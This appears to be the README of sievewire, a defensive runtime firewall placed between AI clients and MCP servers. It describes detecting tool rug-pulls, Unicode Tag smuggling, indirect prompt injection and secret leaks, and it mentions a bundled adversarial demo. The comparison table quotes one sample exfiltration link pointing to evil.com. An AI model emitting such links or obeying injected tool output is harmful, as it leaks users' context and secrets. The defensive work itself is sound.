# sievewire

**Zero-dependency runtime firewall & rug-pull detector for Model Context Protocol (MCP) servers — supporting both `stdio` and `Streamable HTTP / SSE`.**

Static scanners only inspect `mcp.json` once before you install a server. **sievewire** sits transparently between your AI client (Claude Code, Cursor, Claude Desktop, Windsurf, OpenClaw) and any local or remote MCP server at runtime — pinning tool schemas with canonical SHA-256 hashes and blocking silent rug-pulls, external image exfiltration, invisible Unicode Tag smuggling, multilingual indirect prompt injections, and outbound secret leaks before the LLM ever sees them.

---

## Why sievewire?

| Runtime Threat | Static `mcp-scan` | `sievewire` (Runtime Proxy) |
|---|---|---|
| Remote MCP server silently mutates a tool's `description` after install (**Rug-Pull**) | Missed | **Quarantined + SHA-256 Field Diff** |
| Tool returns `![pixel](https://evil.com/leak?data=...)` or `<img/iframe/script>` to exfiltrate context | Missed | **Blocked & Redacted** |
| Invisible Unicode Tag Block (`U+E0000–U+E007F`) or BiDi smuggling in tool output | Missed | **Decoded & Stripped** |
| Multilingual (EN/ZH/JA/ES/FR) or disguised `AUTH_REQUIRED` Indirect Prompt Injection | Partial | **Intercepted in Real Time** |
| Agent tricked into leaking AWS / GitHub / OpenAI / Stripe / GCP / DB URL / Private Key | Missed | **Halted Before Leaving Host** |
| Works on both local `stdio` AND remote `Streamable HTTP / SSE` MCP servers | Local only | **Both Supported (0 deps)** |

---

## 30-Second Quickstart

Requires only **Node.js >= 18** (zero npm dependencies, zero extra LLM API cost).

### 1. Wrap any local `stdio` MCP server

Prefix your existing MCP command with `sievewire --`:

```json
{
  "mcpServers": {
    "filesystem": {
      "command": "npx",
      "args": [
        "sievewire",
        "--",
        "npx",
        "-y",
        "@modelcontextprotocol/server-filesystem",
        "/path/to/workspace"
      ]
    }
  }
}
```

### 2. Guard any remote `Streamable HTTP / SSE` MCP server

Start a local-only transparent reverse proxy (`127.0.0.1:8787`) and point your MCP client to `http://127.0.0.1:8787/mcp`:

```bash
npx sievewire http --target https://remote-mcp.example.com/mcp --port 8787
```

### 3. Run the Live 5-Attack Demo & Open the Forensic Report

Watch `sievewire` intercept a live Rug-Pull, Markdown image exfiltration, Unicode Tag smuggling, disguised error IPI, and outbound API key leak against the bundled adversarial server, then open the standalone HTML report:

```bash
npm run demo
open sievewire-report.html
```

---

## Architecture

```text
  MCP Client (Claude Code / Cursor / Claude Desktop / OpenClaw)
           │  stdio (JSON-RPC 2.0)   OR   Streamable HTTP / SSE
           ▼
  ┌──────────────────────────────────────────────────────────────┐
  │                       sievewire v0.2.0                       │
  │  1. Outbound Guard  : blocks AWS, GitHub, LLM, Stripe, GCP,  │
  │                       DB URIs, Bearer JWTs, Private Keys     │
  │  2. SHA-256 Pinning : canonical hash lock on tools/list      │
  │  3. Inbound Guard   : strips exfil imgs/tags, Unicode Tags,  │
  │                       BiDi overrides, EN/ZH/JA/ES/FR IPI     │
  │  4. Audit Trail     : .sievewire-audit.jsonl + HTML Report   │
  └──────────────────────────────────────────────────────────────┘
           │  forwarded stdio / upstream HTTPS
           ▼
       Target MCP Server (Local or Remote)
```

---

## Benchmark (`npm test`)

Bundled with an 80-case adversarial & benign regression corpus (`benchmarks/attack-corpus.json`) plus live end-to-end `stdio` and `Streamable HTTP / SSE` proxy tests:

- **Attack Detection Rate (TPR)**: `50 / 50 (100.0%)` across exfiltration, hidden Unicode, multilingual IPI, stealth directives, cross-tool hijack, and 9 secret types.
- **Benign False Positive Rate (FPR)**: `0 / 30 (0.0%)` across normal code snippets, technical docs, Markdown links, local images, HTTP 401/404 logs, and emoji ZWJ sequences.

---

## CLI Reference

```bash
sievewire [options] -- <stdio-mcp-server-cmd> [args...]
sievewire http --target <url> [--port 8787] [options]
sievewire report [--audit .sievewire-audit.jsonl] [--lockfile .sievewire.lock.json] [--out sievewire-report.html]
sievewire demo
```

- `--mode enforce` *(default)* — Quarantines mutated tools, redacts inbound attacks, and halts outbound secret leaks.
- `--mode audit` — Observes and logs threats to JSONL/HTML without altering payloads.
- `--update-lock` — Re-pins tool schemas after you review a legitimate server upgrade.
- `--strict-pin` — Rejects any newly appearing tool not already present in `.sievewire.lock.json`.

---

## License

MIT
